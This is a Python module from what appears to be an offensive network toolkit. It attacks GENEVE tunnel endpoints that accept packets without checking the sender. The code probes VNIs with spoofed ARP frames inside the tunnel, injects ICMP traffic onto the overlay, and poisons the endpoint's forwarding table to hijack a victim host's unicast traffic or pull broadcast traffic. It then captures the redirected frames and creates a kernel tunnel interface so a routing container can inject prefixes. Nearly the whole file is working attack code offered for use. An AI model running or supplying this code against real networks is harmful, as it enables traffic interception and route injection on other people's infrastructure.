"""GENEVE overlay reconnaissance.

GENEVE (RFC 8926) tunnels an inner frame inside UDP (default dport 6081). Like
VXLAN it carries a 24-bit VNI, but the base header also carries an explicit
*protocol type* so the inner payload can be a bridged Ethernet frame
(0x6558, "Transparent Ethernet Bridging" -- the default and the mode NSX-T and
OVN use) or a bare L3 packet (0x0800 IPv4 / 0x86DD IPv6). A tunnel endpoint that
receives a GENEVE packet decapsulates it against a locally configured VNI and
either bridges the inner frame onto the overlay segment or routes the inner L3
packet onward -- and, like the rest of the VU#199397 tunnel family
(CERT/CC VU#199397; CVE-2024-7595 for GRE), typical endpoints do NOT verify the
outer source IP is a configured peer. Any host with mere IP reachability to the
UDP port can therefore inject onto the overlay behind the endpoint.

This is the GENEVE companion to routopsy's VXLAN work (Tung Hoang, "From
Spoofing to Tunneling", BH USA 2025 / DEF CON 33) and to the GRE/IP-in-IP/6in4
decapsulate-and-route modules. ``scan()`` proves an endpoint decapsulates
unvalidated GENEVE and floods/learns on the overlay by sending a GENEVE-wrapped
ARP whose sender is our own (spoofed) overlay address and watching for a
re-encapsulated reply -- the signature of flood-and-learn decapsulation. It is
deliberately targeted recon aimed at a single authorised endpoint, not mass
scanning.

Cloud relevance: AWS Gateway Load Balancer inserts inline security appliances by
GENEVE-encapsulating traffic to them on udp/6081, so GENEVE decapsulation is the
fabric primitive behind those appliance-insertion paths as well as behind
on-prem NSX-T / OVN overlays.
"""

from scapy.all import (
    Ether, IP, UDP, ARP, ICMP, Raw, RandShort, AsyncSniffer, sendp, conf,
)
from scapy.contrib.geneve import GENEVE

import ipaddress
import random
import subprocess
import time as _time

import sys
sys.path.append("..")

# IANA-assigned GENEVE UDP port (RFC 8926).
GENEVE_DEFAULT_PORT = 6081

# GENEVE base-header "protocol type" (next-protocol) values. 0x6558 is
# Transparent Ethernet Bridging -- the default, carrying an inner Ethernet frame
# exactly like VXLAN. 0x0800 / 0x86DD carry a bare inner IPv4 / IPv6 packet, the
# L3 "decapsulate-and-route" shape used by e.g. AWS Gateway Load Balancer.
GENEVE_PROTO_ETHERNET = 0x6558
GENEVE_PROTO_IPV4 = 0x0800
GENEVE_PROTO_IPV6 = 0x86DD

BROADCAST_MAC = 'ff:ff:ff:ff:ff:ff'


def random_unicast_mac():
    """Return a random locally-administered *unicast* MAC.

    scapy's RandMAC() can set the least-significant bit of the first octet (the
    group bit), producing a multicast address. Real endpoints and Linux/RouterOS
    bridges silently reject ARP whose sender hardware address is multicast and
    never learn it, so a probe built with such a MAC draws no reply. We force the
    first octet to 0x02: group bit clear (unicast), locally-administered bit set.
    Verified against a physical MikroTik hAP ac3, which only answered once the
    sender MAC was unicast.
    """
    return '02:%02x:%02x:%02x:%02x:%02x' % tuple(random.randint(0, 255) for _ in range(5))


def parse_vni_range(spec):
    """Expand a VNI spec string into a sorted, de-duplicated list of ints.

    Accepts comma-separated singletons and inclusive ``a-b`` ranges, e.g.
    ``"5000"``, ``"1-100"``, ``"1-100,5000,9000-9003"``. VNIs are 24-bit, so
    valid values are 0..16777215; anything outside that raises ValueError.
    """
    vnis = set()
    for chunk in str(spec).split(','):
        chunk = chunk.strip()
        if not chunk:
            continue
        if '-' in chunk:
            lo_s, hi_s = chunk.split('-', 1)
            lo, hi = int(lo_s), int(hi_s)
            if lo > hi:
                lo, hi = hi, lo
            for vni in range(lo, hi + 1):
                vnis.add(vni)
        else:
            vnis.add(int(chunk))
    for vni in vnis:
        if vni < 0 or vni > 0xFFFFFF:
            raise ValueError('VNI {} out of range (0-16777215)'.format(vni))
    return sorted(vnis)


def _overlay_probe_targets(overlay_cidr):
    """Pick inner ARP target(s) and a spoofed source for an overlay subnet.

    We ARP for the two addresses most likely to answer -- the first usable host
    (``.1``, the typical gateway/SVI) and the last usable host (``.254``-style)
    -- and source the probe from a high host address unlikely to collide.
    Returns (list_of_target_ips, source_ip).
    """
    net = ipaddress.ip_network(str(overlay_cidr), strict=False)
    hosts = list(net.hosts())
    if not hosts:
        # /31 or /32 -- just use the network/address itself.
        addr = str(net.network_address)
        return [addr], addr
    targets = [str(hosts[0])]
    if len(hosts) > 1:
        targets.append(str(hosts[-1]))
    src = str(hosts[-2]) if len(hosts) > 2 else str(hosts[0])
    return targets, src


def build_probe(target_ip, vni, overlay_target_ip, overlay_src_ip,
                port=GENEVE_DEFAULT_PORT, src_mac=None):
    """Craft a GENEVE-encapsulated ARP request for one VNI.

    Outer: IP(dst=target endpoint)/UDP(dport=port). GENEVE base header carries
    ``vni`` with protocol type Transparent Ethernet Bridging. Inner: a broadcast
    ARP "who-has overlay_target_ip" from our (spoofed) overlay IP/MAC. If the
    endpoint serves ``vni`` it decapsulates and floods the ARP; a host answering
    teaches it {our MAC -> our outer IP}, so the unicast ARP reply is
    re-encapsulated straight back to us -- confirming the VNI and leaking the
    responder's overlay IP/MAC.
    """
    if src_mac is None:
        src_mac = random_unicast_mac()
    outer = IP(dst=target_ip) / UDP(sport=RandShort(), dport=port)
    geneve = GENEVE(vni=vni, proto=GENEVE_PROTO_ETHERNET)
    inner = (Ether(src=src_mac, dst=BROADCAST_MAC) /
             ARP(op=1, hwsrc=src_mac, psrc=overlay_src_ip,
                 hwdst='00:00:00:00:00:00', pdst=overlay_target_ip))
    return outer / geneve / inner


def parse_reply(packet, port=GENEVE_DEFAULT_PORT):
    """Extract overlay intel from a GENEVE packet, or None if it isn't one.

    Returns a dict with the ``vni`` and, when the inner frame is an ARP reply or
    carries an inner IP, the ``inner_src_mac`` / ``inner_src_ip`` of whatever
    answered on the overlay. ``outer_src`` is the endpoint's underlay source.
    """
    if not packet.haslayer(GENEVE):
        return None
    if packet.haslayer(UDP):
        udp = packet[UDP]
        if port not in (udp.sport, udp.dport):
            return None
    gnv = packet[GENEVE]
    info = {
        'vni': gnv.vni,
        'outer_src': packet[IP].src if packet.haslayer(IP) else None,
        'inner_src_mac': None,
        'inner_src_ip': None,
    }
    inner = gnv.payload
    if inner.haslayer(ARP):
        arp = inner[ARP]
        info['inner_src_mac'] = arp.hwsrc
        info['inner_src_ip'] = arp.psrc
    elif inner.haslayer(Ether):
        eth = inner[Ether]
        info['inner_src_mac'] = eth.src
        if eth.haslayer(IP):
            info['inner_src_ip'] = eth[IP].src
    elif inner.haslayer(IP):
        # L3-mode GENEVE (proto 0x0800): no inner Ethernet, the VNI carries a
        # bare IP packet (e.g. an AWS GWLB appliance path).
        info['inner_src_ip'] = inner[IP].src
    return info


def scan_vni(target_ip, vni, overlay_targets, overlay_src, iface,
             port=GENEVE_DEFAULT_PORT, timeout=2.0):
    """Probe one VNI on one endpoint. Returns a list of discovery dicts (maybe empty).

    Sends an ARP probe for each candidate overlay target and listens for a
    re-encapsulated reply from the endpoint carrying the same VNI.
    """
    bpf = 'udp and src host {} and (port {})'.format(target_ip, port)
    sniffer = AsyncSniffer(iface=iface, filter=bpf, store=True)
    sniffer.start()

    src_mac = random_unicast_mac()
    probes = [build_probe(target_ip, vni, tgt, overlay_src, port=port, src_mac=src_mac)
              for tgt in overlay_targets]
    # sendp at L2 so our chosen inner frame is transmitted verbatim; Scapy fills
    # the outer Ethernet header for the interface.
    for probe in probes:
        sendp(Ether() / probe, iface=iface, verbose=0)

    _time.sleep(timeout)
    captured = sniffer.stop() or []

    found = {}
    for pkt in captured:
        info = parse_reply(pkt, port=port)
        if not info or info['vni'] != vni:
            continue
        key = (info['inner_src_ip'], info['inner_src_mac'])
        if key not in found:
            found[key] = info
    return list(found.values())


def scan(target_ip, vnis, overlay_cidr, iface, ports=None, timeout=2.0,
         progress=None):
    """Sweep ``vnis`` on ``target_ip``. Returns {vni: [discovery, ...]} for live VNIs.

    ``progress`` is an optional callable(vni, port, hits) for live reporting.
    """
    if ports is None:
        ports = [GENEVE_DEFAULT_PORT]
    if overlay_cidr:
        overlay_targets, overlay_src = _overlay_probe_targets(overlay_cidr)
    else:
        # No overlay hint: probe an RFC5737 doc address so an endpoint that
        # floods the frame still reveals itself, though replies are less likely
        # without a real overlay target to ARP for.
        overlay_targets, overlay_src = (['192.0.2.1'], '192.0.2.254')

    results = {}
    for port in ports:
        for vni in vnis:
            hits = scan_vni(target_ip, vni, overlay_targets, overlay_src,
                            iface, port=port, timeout=timeout)
            if progress:
                progress(vni, port, hits)
            if hits:
                results.setdefault(vni, [])
                for h in hits:
                    h['port'] = port
                    results[vni].append(h)
    return results


# ---------------------------------------------------------------------------
# Phase 2 -- overlay injection & FDB poisoning
#
# Once scan() has confirmed an endpoint serves a VNI, the same flood-and-learn
# flaw lets us act *on* the overlay, not just enumerate it. The endpoint
# decapsulates any GENEVE frame we send for that VNI and bridges the inner
# Ethernet frame onto the segment as if it had arrived from a legitimate peer.
# Two primitives follow:
#
#   * reach_overlay() -- encapsulate an arbitrary inner frame (we use an ICMP
#     echo) toward an overlay host and capture the re-encapsulated reply. A
#     returned echo-reply is proof of a live L3 foothold on the segment.
#   * poison_fdb() -- repeatedly announce a chosen inner MAC so the victim
#     endpoint learns {that MAC -> our underlay IP}. Overlay traffic for that MAC
#     (a spoofed victim host, or ff:ff:.. to pull broadcast/unknown-unicast) then
#     floods back to us, giving an interception foothold.
#
# This mirrors the VXLAN follow-through; routopsy's existing OSPF/BGP engine is
# what you point at the overlay once reach_overlay() confirms access.
# ---------------------------------------------------------------------------


def encapsulate(target_ip, vni, inner_frame, port=GENEVE_DEFAULT_PORT,
                proto=GENEVE_PROTO_ETHERNET):
    """Wrap an arbitrary inner frame in a GENEVE packet to ``target_ip``.

    ``inner_frame`` is a scapy frame; for the default Ethernet-bridging
    ``proto`` it must start with an Ether layer (send with sendp over a L2
    Ether() like the probes do, so the NIC fills the underlay header). Pass
    ``proto=GENEVE_PROTO_IPV4``/``_IPV6`` with a bare inner IP packet for the
    L3 decapsulate-and-route shape (e.g. an AWS GWLB appliance path).
    """
    outer = IP(dst=target_ip) / UDP(sport=RandShort(), dport=port)
    geneve = GENEVE(vni=vni, proto=proto)
    return outer / geneve / inner_frame


def resolve_overlay_mac(target_ip, vni, overlay_target_ip, overlay_src_ip, iface,
                        port=GENEVE_DEFAULT_PORT, src_mac=None, timeout=2.0):
    """ARP-resolve one overlay host through the endpoint. Returns its MAC or None.

    Sends a single encapsulated ARP request and returns the hardware address of
    whatever answers for ``overlay_target_ip`` on ``vni``.
    """
    if src_mac is None:
        src_mac = random_unicast_mac()
    bpf = 'udp and src host {} and (port {})'.format(target_ip, port)
    sniffer = AsyncSniffer(iface=iface, filter=bpf, store=True)
    sniffer.start()
    probe = build_probe(target_ip, vni, overlay_target_ip, overlay_src_ip,
                        port=port, src_mac=src_mac)
    sendp(Ether() / probe, iface=iface, verbose=0)
    _time.sleep(timeout)
    captured = sniffer.stop() or []
    for pkt in captured:
        info = parse_reply(pkt, port=port)
        if not info or info['vni'] != vni:
            continue
        if info['inner_src_ip'] == overlay_target_ip and info['inner_src_mac']:
            return info['inner_src_mac']
    return None


def reach_overlay(target_ip, vni, overlay_target_ip, overlay_src_ip, iface,
                  port=GENEVE_DEFAULT_PORT, src_mac=None, timeout=2.0,
                  resolve=True):
    """Prove an L3 foothold: ICMP-echo an overlay host through the endpoint.

    ARP-resolves ``overlay_target_ip`` (unless ``resolve`` is False, in which
    case the echo is sent to broadcast), encapsulates an ICMP echo request from
    our spoofed overlay IP/MAC, and listens for the re-encapsulated echo reply.

    Returns a dict ``{reached, target_mac, reply_src_ip, reply_src_mac, rtt_ms}``
    where ``reached`` is True iff an echo reply came back to our overlay source.
    """
    if src_mac is None:
        src_mac = random_unicast_mac()
    result = {
        'reached': False,
        'target_mac': None,
        'reply_src_ip': None,
        'reply_src_mac': None,
        'rtt_ms': None,
    }

    target_mac = BROADCAST_MAC
    if resolve:
        resolved = resolve_overlay_mac(target_ip, vni, overlay_target_ip,
                                       overlay_src_ip, iface, port=port,
                                       src_mac=src_mac, timeout=timeout)
        if resolved:
            target_mac = resolved
            result['target_mac'] = resolved

    icmp_id = random.randint(0, 0xFFFF)
    icmp_seq = random.randint(0, 0xFFFF)
    inner = (Ether(src=src_mac, dst=target_mac) /
             IP(src=overlay_src_ip, dst=overlay_target_ip) /
             ICMP(type=8, id=icmp_id, seq=icmp_seq) /
             Raw(load=b'routopsy-geneve'))
    pkt = encapsulate(target_ip, vni, inner, port=port)

    bpf = 'udp and src host {} and (port {})'.format(target_ip, port)
    sniffer = AsyncSniffer(iface=iface, filter=bpf, store=True)
    sniffer.start()
    sent_at = _time.time()
    sendp(Ether() / pkt, iface=iface, verbose=0)
    _time.sleep(timeout)
    captured = sniffer.stop() or []

    for p in captured:
        if not p.haslayer(GENEVE):
            continue
        gnv = p[GENEVE]
        if gnv.vni != vni:
            continue
        payload = gnv.payload
        if not payload.haslayer(ICMP) or not payload.haslayer(IP):
            continue
        icmp = payload[ICMP]
        ip = payload[IP]
        # echo-reply (type 0) addressed back to our overlay source, matching id.
        if icmp.type == 0 and icmp.id == icmp_id and ip.dst == overlay_src_ip:
            result['reached'] = True
            result['reply_src_ip'] = ip.src
            result['reply_src_mac'] = payload[Ether].src if payload.haslayer(Ether) else None
            # Use the capture timestamp (libpcap) for a real round-trip figure;
            # wall-clock after the sniffer's sleep would just echo ``timeout``.
            reply_at = float(getattr(p, 'time', 0)) or _time.time()
            result['rtt_ms'] = round((reply_at - sent_at) * 1000, 2)
            break
    return result


def poison_fdb(target_ip, vni, spoof_mac, overlay_src_ip, iface,
               port=GENEVE_DEFAULT_PORT, count=5, interval=0.2,
               overlay_target_ip=None):
    """Teach the victim endpoint {``spoof_mac`` -> our underlay IP} via ARP floods.

    Sends ``count`` GENEVE-encapsulated gratuitous-style ARP frames whose inner
    source MAC is ``spoof_mac``. The endpoint learns the mapping in its FDB, so
    overlay frames destined to ``spoof_mac`` are then tunnelled to us. Use a
    victim host's MAC to hijack its unicast traffic, or ``ff:ff:ff:ff:ff:ff`` to
    draw broadcast / unknown-unicast flooding.

    ``overlay_target_ip`` is the ARP's target (defaults to the source IP, i.e. a
    gratuitous ARP announcing ourselves). Returns the number of frames sent.
    """
    if overlay_target_ip is None:
        overlay_target_ip = overlay_src_ip
    inner = (Ether(src=spoof_mac, dst=BROADCAST_MAC) /
             ARP(op=2, hwsrc=spoof_mac, psrc=overlay_src_ip,
                 hwdst=BROADCAST_MAC, pdst=overlay_target_ip))
    pkt = encapsulate(target_ip, vni, inner, port=port)
    sent = 0
    for _ in range(count):
        sendp(Ether() / pkt, iface=iface, verbose=0)
        sent += 1
        if interval:
            _time.sleep(interval)
    return sent


def sniff_overlay(target_ip, iface, port=GENEVE_DEFAULT_PORT, timeout=10.0,
                  vni=None):
    """Passively capture GENEVE frames from an endpoint and decode inner traffic.

    Useful after poison_fdb() to see the overlay BUM / unicast now flooding to
    us. Returns a list of dicts describing each decapsulated inner frame.
    """
    bpf = 'udp and src host {} and (port {})'.format(target_ip, port)
    sniffer = AsyncSniffer(iface=iface, filter=bpf, store=True)
    sniffer.start()
    _time.sleep(timeout)
    captured = sniffer.stop() or []

    seen = []
    for p in captured:
        if not p.haslayer(GENEVE):
            continue
        gnv = p[GENEVE]
        if vni is not None and gnv.vni != vni:
            continue
        payload = gnv.payload
        rec = {
            'vni': gnv.vni,
            'outer_src': p[IP].src if p.haslayer(IP) else None,
            'eth_src': payload[Ether].src if payload.haslayer(Ether) else None,
            'eth_dst': payload[Ether].dst if payload.haslayer(Ether) else None,
            'inner_src_ip': payload[IP].src if payload.haslayer(IP) else None,
            'inner_dst_ip': payload[IP].dst if payload.haslayer(IP) else None,
            'summary': payload.summary() if hasattr(payload, 'summary') else None,
        }
        seen.append(rec)
    return seen


# ---------------------------------------------------------------------------
# Phase 3 -- kernel GENEVE netdev (routing follow-through)
#
# Phases 1-2 craft GENEVE frames in userspace. To let Routopsy's *existing*
# OSPF/BGP engine run over the overlay we instead give the OS a real L2/L3
# interface on the segment: a kernel GENEVE netdev joined to the victim VNI with
# the victim endpoint as its remote. Once it is up and carries an overlay IP the
# host can ARP/ping overlay neighbours and -- because Routopsy's weaponised FRR
# container runs with --net=host -- that container peers a routing protocol
# straight over the overlay. The operator then drives the normal
# ``--scan --attack ... --interface geneveN --inject <prefix>`` flow.
#
# Unlike the VXLAN netdev, a Linux GENEVE link is point-to-point (a single
# ``remote``) and is not bound to an underlay ``dev`` -- the kernel routes to the
# remote via the host routing table. NB: creating kernel tunnel netdevs
# hard-hangs some virtio guests (observed on Ludus/Proxmox VMs); run this on bare
# metal. Validated on a Raspberry Pi attacker against a MikroTik endpoint.
# ---------------------------------------------------------------------------


def geneve_interface_name(vni):
    """Deterministic netdev name for a VNI, e.g. 5000 -> 'gnv5000'.

    Linux caps interface names at 15 characters; VNIs are 24-bit (<= 8 digits)
    so 'gnv' + digits always fits.
    """
    return 'gnv{}'.format(int(vni))


def build_geneve_commands(vni, remote_endpoint, local_ip=None,
                          port=GENEVE_DEFAULT_PORT, name=None, ttl=64):
    """Build the ``ip`` argv lists that bring up a kernel GENEVE netdev for one VNI.

    Returns a list of command argv lists (no shell), in order:
      1. ip link add <name> type geneve id <vni> remote <endpoint>
         dstport <port> ttl <ttl>
      2. ip link set <name> up
      3. ip addr add <local_ip> dev <name>        (only if local_ip given)

    ``remote_endpoint`` is the victim endpoint's underlay IP (the GENEVE link is
    point-to-point, so this is where our encapsulated frames go). ``local_ip`` is
    the overlay address to claim (CIDR, e.g. 10.123.123.66/24). Pure/string-only
    so it is unit-testable without touching the kernel.
    """
    if name is None:
        name = geneve_interface_name(vni)
    cmds = [
        ['ip', 'link', 'add', name, 'type', 'geneve', 'id', str(int(vni)),
         'remote', str(remote_endpoint), 'dstport', str(int(port)),
         'ttl', str(int(ttl))],
        ['ip', 'link', 'set', name, 'up'],
    ]
    if local_ip:
        cmds.append(['ip', 'addr', 'add', str(local_ip), 'dev', name])
    return cmds


def build_geneve_teardown_command(name):
    """Build the ``ip link del`` argv list that removes a kernel GENEVE netdev."""
    return ['ip', 'link', 'del', str(name)]


def bring_up_geneve(vni, remote_endpoint, local_ip=None, port=GENEVE_DEFAULT_PORT,
                    name=None, runner=None):
    """Create + bring up a kernel GENEVE netdev for ``vni``. Returns its name.

    Shells out to iproute2 (the process must already be root -- Routopsy is run
    under sudo). ``runner`` is an injectable callable(argv) -> None for tests; it
    defaults to ``subprocess.check_call``. Raises on failure after attempting to
    clean up a half-created interface.
    """
    if name is None:
        name = geneve_interface_name(vni)
    if runner is None:
        runner = lambda argv: subprocess.check_call(argv)
    cmds = build_geneve_commands(vni, remote_endpoint, local_ip=local_ip,
                                 port=port, name=name)
    try:
        for argv in cmds:
            runner(argv)
    except Exception:
        # Best-effort cleanup so a failed bring-up doesn't leave a dangling link.
        try:
            runner(build_geneve_teardown_command(name))
        except Exception:
            pass
        raise
    return name


def tear_down_geneve(name, runner=None):
    """Delete a kernel GENEVE netdev by name. Returns True on success, else False."""
    if runner is None:
        runner = lambda argv: subprocess.check_call(argv)
    try:
        runner(build_geneve_teardown_command(name))
        return True
    except Exception:
        return False
